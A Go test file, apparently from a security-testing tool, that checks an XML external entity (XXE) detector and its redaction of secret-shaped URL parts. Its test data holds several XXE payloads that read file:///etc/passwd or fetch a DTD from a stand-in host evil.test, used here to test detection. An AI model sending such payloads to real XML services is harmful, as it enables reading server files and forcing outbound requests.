package xxe

import (
	"strings"
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// 2026-12-23 adversarial review (Lane Y): secret-shaped
// endpoint segments/host labels printing verbatim, and
// hand-built Detail printing method/endpoint/marker/
// identities unscrubbed. Entity shapes probed correct
// are pinned alongside.

func TestAdversarialSecretShapesRedacted(t *testing.T) {
	secret := "ghp_" + "abcdefghij"
	body := `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r/>`
	entries := Analyze([]models.Exchange{{
		Method: "POST", Status: 200, IdentityLabel: "alice",
		URL:         "https://" + secret + ".example.test/xml/" + secret,
		RequestBody: body,
	}})
	if len(entries) != 1 {
		t.Fatalf("entries = %+v", entries)
	}
	if joined := entries[0].Endpoint + " " + entries[0].Detail(); strings.Contains(joined, secret) {
		t.Errorf("secret leaked: %s", joined)
	}
	hand := Entry{
		Method: "POST", Verdict: VerdictExternalEntityServed,
		Endpoint:   "https://app.example.test/xml/" + secret,
		Marker:     secret,
		Identities: []string{"alice@example.test"},
		Hits:       1, Statuses: []int{200},
	}
	if d := hand.Detail(); strings.Contains(d, secret) ||
		strings.Contains(d, "alice@example.test") {
		t.Errorf("hand-built Detail leaked: %s", d)
	}
	plain := Entry{
		Method: "POST", Verdict: VerdictExternalEntityServed,
		Endpoint:   "https://app.example.test/xml",
		Marker:     MarkerXMLExternalEntity,
		Identities: []string{"alice"}, Hits: 1, Statuses: []int{200},
	}
	if d := plain.Detail(); !strings.Contains(d, "https://app.example.test/xml") ||
		!strings.Contains(d, MarkerXMLExternalEntity) || !strings.Contains(d, "alice") {
		t.Errorf("plain Detail mangled: %s", d)
	}
}

func TestAdversarialEntityShapesPinned(t *testing.T) {
	for name, body := range map[string]string{
		"param":    `<!DOCTYPE r [<!ENTITY % x SYSTEM "http://evil.test/dtd"> %x;]><r/>`,
		"public":   `<!DOCTYPE r [<!ENTITY x PUBLIC "-//X//EN" "http://evil.test/dtd">]><r/>`,
		"ndata":    `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd" NDATA gif>]><r/>`,
		"pewrap":   `<!DOCTYPE r [<!ENTITY % a "<!ENTITY x SYSTEM 'file:///etc/passwd'>"> %a;]><r/>`,
		"nospace[": `<!DOCTYPE r[<!ENTITY x SYSTEM "file:///etc/passwd">]><r/>`,
	} {
		if got := detectMarkers(body); len(got) != 1 || got[0] != MarkerXMLExternalEntity {
			t.Errorf("%s markers = %v, want [xml_external_entity]", name, got)
		}
	}
	for name, body := range map[string]string{
		"internal":  `<!DOCTYPE r [<!ENTITY x "hello">]><r>&x;</r>`,
		"comment":   `<!-- <!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]> --><r/>`,
		"cdata":     `<r><![CDATA[<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>]]></r>`,
		"formfeed":  "<!DOCTYPE\fr [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r/>",
		"unrefwrap": `<!DOCTYPE r [<!ENTITY % a "<!ENTITY x SYSTEM 'file:///etc/passwd'>">]><r/>`,
		"garbage":   `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd" GARBAGE>]><r/>`,
	} {
		if got := detectMarkers(body); len(got) != 0 {
			t.Errorf("%s markers = %v, want none", name, got)
		}
	}
}
